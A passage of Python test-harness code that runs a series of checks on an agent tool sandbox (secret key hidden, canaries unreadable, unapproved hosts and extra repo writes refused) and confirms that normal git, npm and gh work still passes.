        "gh_pr_create": gh_steps.get("gh_pr_create", {}).get("rc") == 0 and len(snap["pr_creations"]) > 0,
    }
    passed = all(sub.values())
    failed = [k for k, v in sub.items() if not v]
    summary = "all 5 normal workflows passed" if passed else f"failed={failed} ok={[k for k, v in sub.items() if v]}"
    raw = (
        f"subchecks={sub}\n"
        f"GH_RES rc={gh_res.returncode}\nSTDOUT:\n{gh_res.stdout}\nSTDERR:\n{gh_res.stderr}\n"
        f"NPM_RES rc={npm_res.returncode}\nSTDOUT:\n{npm_res.stdout}\nSTDERR:\n{npm_res.stderr}\n"
        f"pr_creations={snap['pr_creations']}\n"
        f"allowed_repo_refs={snap['allowed_repo_refs']}"
    )
    return CheckResult(8, "Normal work (git/npm/gh)", "PASS" if passed else "FAIL", summary, raw)


def run_all_checks(adapter: ToolAdapter, ctx: ToolContext) -> List[CheckResult]:
    steps, elapsed, setup_log = adapter.setup(ctx)
    return [
        check_1_key_hidden_from_agent(adapter, ctx),
        check_2_canaries_unreadable(adapter, ctx),
        check_3_unapproved_host_gets_nothing(adapter, ctx),
        check_4_second_repo_write_refused(adapter, ctx),
        check_5_reflected_key_scrubbed(adapter, ctx),
        check_6_same_uid_cannot_read(adapter, ctx),
        check_7_same_uid_cannot_use(adapter, ctx),
        check_8_normal_work(adapter, ctx),
        CheckResult(
            9,
            "Setup (steps & time)",
            "PASS",
            f"{steps} step(s), {elapsed:.2f}s ({elapsed/60.0:.2f}m)",
            setup_log,
        ),
    ]
